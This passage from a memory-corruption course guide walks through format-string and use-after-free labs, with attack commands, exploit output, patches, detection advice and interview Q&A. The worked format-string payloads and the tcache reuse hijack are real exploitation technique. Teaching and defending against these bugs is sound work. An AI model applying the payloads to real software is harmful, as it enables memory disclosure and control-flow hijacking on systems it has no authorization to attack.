[LAB.md](../modules/04-memory-corruption/labs/format-string/LAB.md) · [SOLUTION.md](../modules/04-memory-corruption/labs/format-string/SOLUTION.md) · Medium · 1–2 h · folder `modules/04-memory-corruption/labs/format-string`

**Goal:** use a `printf(user_input)` bug to read a secret out of memory — no crash, no overflow. Then patch to a constant format and watch the leak vanish. The lab focuses on the deterministic **read** primitive; `%n` write and GOT overwrite are stretch goals.

**The bug (file + line).** `vulnerable/fmt.c`, in `main()`: `printf(line);` where `line` is attacker input from `fgets`. `printf` treats its first argument as the format string, so any specifiers in the user's input are interpreted. It pulls one argument per specifier from where the calling convention keeps them — on x86-64 the registers `rsi, rdx, rcx, r8, r9` first, then successive 8-byte stack slots, which is exactly where the input buffer sits. The program conveniently prints the secret's address (`char secret[32] = "S3CR3T-canary-2f9a";`).

**The attack, step by step:**
1. **Leak the stack:** `echo 'AAAA %p %p %p %p %p %p %p %p' | /tmp/fmt`. Real output (trimmed):
   ```
   secret is stored at 0x404060
   enter text: you said: AAAA 0x7ffdadd42d20 (nil) (nil) 0xa (nil) 0x2070252041414141 ...
   ```
   The 6th `%p` value, `0x2070252041414141`, contains `41414141` (our `AAAA`) and `20252070` (`" %p "`). So **our buffer begins at argument index 6** (the `(nil)`/`0xa` before it are leftover register/stack junk).
2. **Confirm the index** with a positional read: `echo 'AAAA %6$p' | /tmp/fmt` shows our input bytes in slot 6.
3. **Leak the secret:** `python3 exploit/exploit.py /tmp/fmt`. Real output:
   ```
   [*] secret @ 0x404060
   [*] our qword is at argument index 6
   [*] program said: enter text: you said: S3CR3T-canary-2f9a....`@@
   [*] address slot = 7
   EXPLOIT SUCCEEDED: leaked the secret via format string
   ```
   The exploit put `%7$s` (padded to 8-byte alignment) at the *start* and the address `0x404060` as the trailing 8-byte slot (which lands at index 7). `printf` reached `%7$s`, took slot 7 (= the planted address), dereferenced it as `char*`, and printed the secret. No memory was corrupted — pure read.

**The crucial NUL-byte trick:** `printf` stops at the first NUL in the format. An address like `0x404060` contains NUL bytes (the high zeros), so leading with it would end the format before any `%s` runs. Put the `%N$s` specifier **first** (padded to a multiple of 8) and the raw address **last**, so its NULs come after all conversions. The exploit also loops `k` over `idx, idx+1, …` because the exact slot the trailing address occupies depends on the padded prefix length; it converged at slot 7.

**The fix (`patched/fmt.c`):**
```c
printf("%s", line);   // constant format, data as an argument
```
The format is now a literal, so no user byte is ever a conversion; user data flows only through `%s`. The patched build also defines `-D_FORTIFY_SOURCE=2`, which makes glibc abort on `%n` in a writable-memory format — a second layer if a format bug reappears. You can confirm: `echo '%6$s.AAAA' | /tmp/fmtp` prints `you said: %6$s.AAAA` literally.

**What the fix does NOT cover:** partly attacker-controlled formats still passed as the format (`printf(prefix_plus_user)`), and logging frameworks fed untrusted templates. FORTIFY also would *not* stop this read primitive (`%s`) — only the write primitive (`%n`). The absolute rule: never pass untrusted data as the format argument, in any language.

**Detection:** `-Wformat -Wformat-security -Werror=format-security` catches `printf(variable)` at build time (the vulnerable build emits exactly this warning); Semgrep/CodeQL rules for non-literal format arguments; FORTIFY aborts / crashes inside `vfprintf` at runtime.

**What test.sh checks:** builds both binaries, runs the exploit (under `setarch -R`) on the vulnerable build (must exit 0) and the patched build (must print `EXPLOIT FAILED`), and separately confirms the patched program echoes `%6$s` literally. Recorded result: **PASS** — the patched run "could not locate buffer slot" because no specifier is interpreted.

### Lab 04.3: Use-after-free → tcache reuse → hijacked call

[LAB.md](../modules/04-memory-corruption/labs/use-after-free/LAB.md) · [SOLUTION.md](../modules/04-memory-corruption/labs/use-after-free/SOLUTION.md) · Medium–Hard · 2–3 h · folder `modules/04-memory-corruption/labs/use-after-free`

**Goal:** free a heap object that holds a function pointer, keep using the dangling pointer, reclaim the freed chunk with attacker data, and make the program call through the overwritten pointer to `win()`. Then patch (free-then-NULL + no heap function pointer) and watch it fail.

**The bug (file + line).** `vulnerable/uaf.c`: `struct session { char user[24]; void (*greet)(struct session *); }` — a function pointer at offset 24. The `free` command does `free(s)` but **never sets `s = NULL`** (dangling pointer). The `greet` command (line 69) calls `s->greet(s)` through that stale pointer. Because glibc's **tcache** returns the most-recently-freed chunk of a size class first (LIFO), allocating a same-size object reclaims the freed session's exact chunk.

The session is 32 bytes (`char user[24]` + 8-byte pointer) → a `0x20` chunk. Offset 24 = `p[3]` for an 8-byte-element array = the `greet` slot.

```
 new  : s ─▶ C { user, greet=real_greet }
 free : free(C) → C goes to tcache[0x20];  s STILL points at C  (dangling)
 alloc: malloc(32) pops C back;  write &win at offset 24
 greet: s->greet(s)  ==  (*(C+24))(s)  ==  win(s)   ✗ hijacked
```

**The attack, step by step:**
1. **Observe the reclaim:** `printf 'winaddr\nnew\nfree\nalloc deadbeef\ngreet\n' | /tmp/uaf`. Real output:
   ```
   win is at 0x4012e4
   [new] session at 0x870f2b0 (size 32)
   [free] freed
   [alloc] reclaimed 0x870f2b0, planted 0xdeadbeef at offset 24
   Segmentation fault
   ```
   `reclaimed 0x870f2b0` is the **same address** as `session at 0x870f2b0` — that's the UAF primitive. Planting the bogus `0xdeadbeef` crashed (SIGSEGV) because `greet` dereferenced it.
2. **Fire it with a real address:** `python3 exploit/exploit.py /tmp/uaf`. The exploit reads `&win` from `winaddr`, then drives `new; free; alloc <&win>; greet`. Real output:
   ```
   [*] win = 0x4012e4
   [new] session at 0x4062b0 (size 32)
   [free] freed
   [alloc] reclaimed 0x4062b0, planted 0x4012e4 at offset 24
   [win] called through a dangling pointer
   WIN
   [*] reclaimed the freed chunk (0x4062b0)
   EXPLOIT SUCCEEDED: called win() via use-after-free
   ```
   Offset 24 now holds `0x4012e4` (= `&win`); `greet` called straight into `win()`.
3. **See it with ASan:** `gcc -O1 -g -fsanitize=address -o /tmp/uaf-asan vulnerable/uaf.c; printf 'new\nfree\ngreet\n' | /tmp/uaf-asan`. Real output (trimmed):
   ```
   ==6959==ERROR: AddressSanitizer: heap-use-after-free on address 0x503000000058 ...
   READ of size 8 at 0x503000000058 thread T0
       #0 ... in main vulnerable/uaf.c:69
   SUMMARY: AddressSanitizer: heap-use-after-free vulnerable/uaf.c:69 in main
   ```
   ASan pins the bug to the exact line — why it belongs in CI and fuzzing.

**The fix (`patched/uaf.c`) — two independent fixes:**
```c
struct session { char user[24]; int kind; };   // no raw callable pointer (28 bytes, not 32)
...
free(s); s = NULL;                              // FIX 1: no dangling pointer
...
if (!s) { puts("[greet] no active session"); continue; }   // guard
do_greet(s);                                    // FIX 2: dispatch by integer kind via switch
```
- **Fix 1 (free-then-NULL)** is the real bug fix: the dangling pointer is gone, so a stale `greet` sees `s == NULL` and refuses.
- **Fix 2 (no function pointer in the heap object)** removes the *target*: even if a stale object were reused, there's no pointer to overwrite, and `win()` is unreachable through the `switch`. (Mirrors C++ CFI hardening and the "no function pointers in heap objects" guideline.)

Either fix alone stops this exploit; together they kill the bug and the primitive.

**What the fix does NOT cover:** other objects in the program; UAFs that corrupt non-pointer but security-relevant data; the general difficulty of getting free/NULL right everywhere by hand. The industry answer: memory-safe languages (Rust ownership, GC'd Go/Java/Swift), and for C/C++ hardened allocators (Scudo, hardened_malloc, GWP-ASan), ASan in testing, and CFI.

**Detection:** ASan/MSan in CI and fuzzing (reports both the free and the use stack traces); clang-tidy/CodeQL use-after-free queries; coding standards that require `p = NULL` after `free` (a `free_and_null` macro / `__attribute__((cleanup))`); in prod, hardened allocators detect double-free and some UAFs, GWP-ASan samples a fraction of allocations, and crash telemetry clusters on the same free/use site.

**What test.sh checks:** builds the vulnerable (no-PIE, no canary) and patched (`-fPIE -pie -fstack-protector-strong -D_FORTIFY_SOURCE=2`) binaries; runs the exploit (under `setarch -R`) on each — vulnerable must exit 0, patched must print `EXPLOIT FAILED`; and (informational) builds an ASan version and confirms it flags `heap-use-after-free`. Recorded result: **PASS**. Tells in the patched run: session is **28 bytes** (24 + a 4-byte `int kind`), and after `free` the `greet` command reports `no active session`.

### Project 04 (portfolio): Harness a real C parser — fuzz it, break it, fix it, prove it

[project.md](../modules/04-memory-corruption/project.md). Take a small real C/C++ parser of an untrusted format (image/font/archive/config/protocol — ideally one with known historical CVEs), and:

- **Fuzz harness:** an `LLVMFuzzerTestOneInput` entry point with libFuzzer or AFL++, built `-fsanitize=address,undefined`, with a seed corpus and a dictionary.
- **Triage:** for each unique crash, the sanitizer report, the minimized faulting input, the root cause (overflow/UAF/integer/…), and the primitive it yields.
- **PoC:** at least a reliable crash; ideally one control-flow demo (reach a `win`/`rip` control) in a `-no-pie`/ASLR-off build, *exactly like the labs*, with a clear note of what a real exploit would add (leak, ROP) on a hardened build.
- **Fix + proof:** a source patch, the fuzzer running clean on the old corpus, and a regression test with the minimized input.
- **Build-hardening report:** `checksec` before/after; enable canary, PIE, full RELRO, FORTIFY, `-fcf-protection`; document anything that breaks the build.
- **Should-haves:** run the parser in a **seccomp-sandboxed** child (Module 03) and demonstrate it killing an attempted `execve`; coverage reporting; CI integration (OSS-Fuzz style, bounded time per PR).
- **Nice-to-haves:** rewrite the vulnerable function in Rust or bounds-checked C++ and show the bug class is gone; compare ASan vs Valgrind vs MTE.

Interview pitch: *"I fuzzed a real parser, found a `<bug class>`, root-caused it from the ASan trace, fixed it, and proved the fix by re-fuzzing. Then I sandboxed the parser so the next bug isn't game over."*

---

## 5. Commands to remember

| Command | What it does | Where to run it |
|---|---|---|
| `make lab-shell` | enter the x86-64 lab container (Rosetta on Apple Silicon) | repo root, Mac |
| `make test-labs M=04` | run all three Module 04 lab tests | repo root, in `lab`/container |
| `bash test.sh` | run one lab's test (from its folder) | lab folder, in container |
| `gcc -O0 -g -fno-stack-protector -no-pie -o vuln vuln.c` | build a *vulnerable* binary (canary off, fixed addresses) | container |
| `gcc ... -fstack-protector-strong -D_FORTIFY_SOURCE=2 -fPIE -pie -Wl,-z,relro,-z,now` | build with all standard mitigations | container |
| `gcc -fsanitize=address,undefined -g ...` | build with ASan + UBSan to catch bugs at runtime | container |
| `checksec --file=./bin` | show which mitigations a binary has (NX, canary, PIE, RELRO) | container |
| `readelf -lW ./bin` / `readelf -hW ./bin` | program headers (look for `GNU_STACK RWE`) / ELF type (`DYN` = PIE) | container |
| `nm ./bin \| grep __stack_chk_fail` | is the stack canary compiled in? | container |
| `cat /proc/self/maps` | see a process's memory regions and permissions | container |
| `gdb -q ./bin` → `break`, `run`, `next`, `stepi`, `x/i`, `info registers rip` | step through and watch the hijack | x86 VM (not under Rosetta) |
| `objdump -d ./bin` | disassemble (find where `buf`/`handler` sit relative to `rbp`) | container |
| `ROPgadget --binary ./bin` / `ropper` | list ROP gadgets | container |
| `pwn cyclic 200` / `pwn cyclic -l 0x6161...` | make a unique pattern / look up the crash offset | container |
| `setarch "$(uname -m)" -R prog` | run with ASLR disabled, for deterministic exploits | container (Linux only) |
| `printf '\x04\x00\x00\x00AAAA' \| ./vuln` | feed a length-prefixed record on stdin | container |

> On this Mac, `setarch` and the GNU `-z relro` linker flags are unavailable, so the labs run in the container, not natively.

---

## 6. Defense in depth

No single control is enough. Each stops some things and misses others.

| Control | Layer | Stops what | Does NOT stop |
|---|---|---|---|
| **Bounds checks / safe APIs** | Source | the overflow itself | UAF, logic bugs, bugs elsewhere |
| **free-then-NULL, no heap function pointers** | Source | use-after-free control hijack | other dangling refs; non-pointer corruption |
| **Constant format strings** | Source | format-string read/write | partly-controlled formats elsewhere |
| **NX / DEP** | Build/HW | executing injected shellcode | code reuse (ROP/ret2libc) |
| **Stack canary** | Build | linear return-address overwrite | function-pointer/GOT overwrite; non-linear writes; leaked canary |
| **ASLR + PIE** | OS/Build | hardcoded-address exploits | exploits with an info leak; partial overwrites |
| **Full RELRO** | Build | GOT overwrite | other writable targets |
| **FORTIFY_SOURCE** | Build | known-size overflow; `%n` in writable format | unknown-size copies; non-libc code |
| **CFI + CET/shadow stack** | Build/HW | ROP and invalid indirect calls | data-only attacks; allowed-target confusion |
| **MTE / PAC** | HW | most overflow/UAF (probabilistic) | guessed tags; leaked signed pointers |
| **Hardened allocator / GWP-ASan** | Runtime | double-free, some UAF/overflow | all bugs; low sampling misses rare paths |
| **ASan + fuzzing in CI** | Testing | reachable memory bugs before release | paths the fuzzer never reaches |
| **Memory-safe language** | Design | entire bug classes | `unsafe`/FFI; logic bugs; resource exhaustion |
| **Sandboxing (seccomp, process isolation)** | Architecture | turning code-exec into full compromise | the code-exec *within* the sandbox |

---

## 7. Common mistakes

1. **Trusting a length field** from input and using it as a copy size without a bounds check (lab 04.1).
2. **Off-by-one** (`<=` vs `<`, forgetting the NUL terminator): overwrites one adjacent byte — often enough (a NUL into a size field, one byte of saved rbp).
3. **`strcpy`/`strcat`/`sprintf`/`gets`** instead of bounded forms; and misusing `strncpy`, which may not NUL-terminate.
4. **Using a pointer after `free`** or after the owner freed it; **double-free** on error paths (lab 04.3).
5. **`printf(user)`**, `syslog(user)`, logging frameworks fed untrusted templates (lab 04.2).
6. **Integer overflow in size math** (`n * size`, `len + 1`) and signed/unsigned confusion.
7. **Assuming mitigations make bugs safe.** "ASLR is on" is a speed bump, not a fix.
8. **Shipping binaries without mitigations** (no canary, no PIE, exec stack) because a flag got dropped — gate with `checksec`.
9. **Not fuzzing parsers** of untrusted formats — the single highest-value testing you can do.
10. **Reinventing memory management** in C when a memory-safe language or a well-reviewed library would do.
11. **Ignoring compiler warnings**, especially `-Wformat-security`, `-Warray-bounds`, `-Wstringop-overflow`.
12. **`unsafe` Rust / FFI without the same scrutiny** you'd give C — the guarantees stop at the boundary.

---

## 8. Interview questions, with short answers

**1. Walk me through what happens to the stack during an x86-64 function call.**
The caller puts args 1–6 in `rdi, rsi, rdx, rcx, r8, r9` (further args pushed right-to-left), then `call` pushes the return address and jumps. The callee pushes `rbp`, sets `rbp=rsp`, and subtracts from `rsp` for locals (and maybe a canary just below the saved rbp). On return, `leave` restores rsp/rbp and `ret` pops the return address into `rip`. An overflow in a local can overwrite, in order of address: other locals, the canary, saved rbp, the return address.

**2. Why can't a stack overflow just run shellcode on the stack anymore?**
NX/DEP marks the stack non-executable, so jumping to shellcode there faults. Attackers use code reuse: ret2libc (return into `system` with `rdi` → `"/bin/sh"`) or ROP (chain gadgets ending in `ret`, e.g. call `mprotect` to make a region executable, then run shellcode). Shellcode still works where W^X isn't enforced, like JIT pages.

**3. Explain ASLR and how exploits defeat it.**
ASLR randomizes the base of the stack, heap, mmap/libraries and (with PIE) the executable each run. Offsets within a region stay fixed, so leaking one address (format string, out-of-bounds read, uninitialized-memory disclosure) reveals the whole region. Other bypasses: partial overwrites of the low bytes (fixed within a page), low entropy on 32-bit, brute force where the process respawns, and non-PIE executables with a fixed base.

**4. What is a stack canary and what are its limits?**
A random value placed between the locals and the saved rbp/return address at function entry, checked before return; a linear overflow reaching the return address also corrupts it, and the mismatch aborts via `__stack_chk_fail`. Limits: it doesn't protect data *below* it (adjacent function pointers, as in lab 04.1); it's bypassed if leaked then rewritten with the same value; and it doesn't stop targeted/arbitrary writes that skip over it. It has a NUL byte to thwart string-based leaks.

**5. Explain a use-after-free and how it becomes code execution.**
A pointer is used after its object was freed. If an attacker allocates a same-size object in between, the allocator (glibc tcache, LIFO per size class) hands back the freed chunk, so attacker bytes now back the stale object. When the program dereferences a function pointer/vtable in it, it calls attacker-chosen code. Fixes: null the pointer after free, smart pointers/ownership, no raw function pointers in heap objects, memory-safe languages or hardened allocators.

**6. How does a format-string bug give both a read and a write primitive?**
`printf(user)` makes user input the format. `%p`/`%x` and positional `%n$p` read successive arg slots (registers then stack, where the user's buffer lives); combined with `%s` on a pointer the attacker placed, that's an arbitrary read. `%n` writes the count of characters printed so far to the pointer in the current slot; with width specifiers and positional `%n` (often split into `%hn` halves), that's an arbitrary write. Fix: never pass untrusted data as the format; `_FORTIFY_SOURCE` blocks `%n` in writable formats.

**7. What is ROP and what stops it?**
Return-Oriented Programming chains short existing sequences ("gadgets") ending in `ret` to compute anything without injecting code, defeating NX. Stopped or hindered by CFI (restricting indirect-call/return targets), hardware shadow stacks / Intel CET (a protected copy of return addresses that must match), and ASLR without a leak (you can't locate gadgets). Attackers then shift to JOP/COP or data-only attacks.

**8. How do integer bugs lead to memory corruption?**
A size computed from input can wrap (`n*size`, `len+1` → 0), be negative then reinterpreted as a huge `size_t`, or be truncated into a smaller field. The allocation ends up too small or the copy too large → heap overflow. Signed overflow is UB, so hand-written checks may be optimized away. Use `calloc`/`reallocarray`, `__builtin_*_overflow`, consistent `size_t`, and UBSan.

**9. What's the difference between CFI, shadow stacks, and MTE?**
CFI (software) checks that indirect calls target a function of a valid *type* — forward-edge control flow. Shadow stacks / Intel CET protect the *backward* edge: a hardware copy of return addresses that must match on `ret`, killing ROP (CET's IBT also constrains indirect branches). MTE (ARM memory tagging) is orthogonal: it tags pointers and memory and faults on mismatch, catching spatial (overflow) and temporal (UAF) bugs probabilistically regardless of control flow. They compose.

**10. You maintain a 2M-line C++ service. What's your memory-safety strategy?**
Turn on all build mitigations (canary, PIE, full RELRO, FORTIFY, `-fcf-protection`, CFI where feasible) and `-Werror` for the dangerous warnings; run the suite under ASan+UBSan and continuously fuzz every untrusted-input parser with ASan in CI; add CodeQL/Semgrep; adopt a hardened allocator + GWP-ASan in prod for field detection; incrementally rewrite the highest-risk components (new code and parsers first) in Rust behind stable interfaces, measuring the bug rate. Sandbox the parsers so a residual bug isn't full compromise.

**11. Why is `strncpy` not a safe drop-in for `strcpy`?**
`strncpy(dst, src, n)` copies at most n bytes but does *not* NUL-terminate if `src` is at least n bytes long, leaving `dst` unterminated and causing later overreads. It also zero-pads the whole buffer (a cost). Prefer `snprintf`, `strlcpy`-like helpers, or explicit length handling, and always ensure termination.

**12. What is W^X and where is it violated legitimately?**
Write-xor-execute: no page is both writable and executable, so you can't write code then run it. Legitimate violations: JIT compilers (JS engines, the JVM, LuaJIT) that generate code at runtime; they mitigate by writing to a separate mapping then flipping it to executable, W^X JIT hardening, and MPROTECT policies. Those writable-then-executable windows are prime exploit targets.

**13. How does the glibc tcache work and why does it matter for exploitation?**
Since glibc 2.26 each thread has a tcache: per-size-class single-linked LIFO bins holding up to 7 freed chunks. `free` pushes; `malloc` pops from it first. For exploitation this makes reuse deterministic (free then same-size malloc returns the same chunk → reliable UAF reclaim) and enables tcache poisoning (overwrite a freed chunk's `next` to make malloc return an arbitrary address). Hardening added a per-bin key (catches simple double-frees) and safe-linking (mangles `next` since 2.32).

**14. You found a one-byte NUL overflow past a heap buffer. Is it exploitable?**
Possibly, very. A single NUL into the adjacent chunk's size field (the "poison NULL byte") can shrink/merge chunks and create overlapping allocations, leading to a controlled write (House of Einherjar-style). Exploitability depends on heap layout, allocator version (safe-linking, size sanity checks), and whether you can groom allocations. Never dismiss a small overflow — reason about what the clobbered byte controls.

**15. Why are memory-safety mitigations an "arms race," and what's the way out?**
Each mitigation blocked one link and attackers added a step: NX → ROP, ASLR → info leaks, canaries → canary leaks and targeted writes, RELRO → other targets, ROP → CFI/CET → data-only and JOP. The defender must stop every path; the attacker needs one. The structural way out is memory safety (Rust and GC'd languages) that removes the bug classes, plus sandboxing so residual bugs don't mean full compromise.

---

## 9. If you remember nothing else

1. **Every exploit is a chain:** bug → primitive → control target → code execution. Reason in *primitives*, not vibes.
2. **Data becomes code when you control a jump target:** a return address, a function pointer/vtable, or a GOT entry.
3. **The three lab bugs:** stack overflow (write past a buffer into an adjacent pointer), format string (`printf(user)` reads/writes memory), use-after-free (free + keep using + reclaim with attacker data). Each hijacks an indirect call to `win()`.
4. **The source fixes are simple and real:** bounds-check the length; `printf("%s", line)`; `free(s); s = NULL;` (plus remove the heap function pointer). Mitigations are extra layers, not the fix.
5. **NX forced code reuse (ret2libc/ROP); ASLR forces an info leak; the canary guards only the return address, not data below it** — which is exactly why lab 04.1 overwrites the function pointer instead.
6. **glibc tcache makes heap reuse deterministic** (LIFO per size class), which is what makes the UAF lab reproducible with no grooming.
7. **Integer bugs are a top root cause** of overflows: wrap, signed/unsigned confusion, truncation. Signed overflow is UB, so the compiler can delete your check.
8. **~70% of serious C/C++ CVEs are memory-safety bugs**, and the mitigation arms race can't be won bug-by-bug. The way out is memory-safe languages plus sandboxing.
9. **Fuzz every parser of untrusted input with ASan** — the single highest-value testing — and gate `checksec` in CI so a mitigation never silently drops.
10. **Only test software you own or are authorized to test.** These labs print their own secret addresses on your own machine for exactly that reason; pointing these techniques elsewhere is a crime.

---

**Further reading** (from the README): Aleph One, ["Smashing the Stack for Fun and Profit"](http://phrack.org/issues/49/14.html) (Phrack 49, 1996); *The Shellcoder's Handbook*; *Hacking: The Art of Exploitation*; Shacham, ["The Geometry of Innocent Flesh on the Bone" (ROP)](https://hovav.net/ucsd/papers/s07.html) (CCS 2007); shellphish [how2heap](https://github.com/shellphish/how2heap); Szekeres et al., ["SoK: Eternal War in Memory"](https://oakland10.cs.virginia.edu/) (IEEE S&P 2013); Intel CET, ARM MTE/PAC whitepapers, LLVM CFI docs, glibc `_FORTIFY_SOURCE` docs; pwn.college, Nightmare, ROP Emporium, pwnable.kr/tw, pwntools docs; Microsoft and Google Project Zero writeups; CISA/NSA/ONCD memory-safety guidance; *The Rust Programming Language* (ownership chapters).
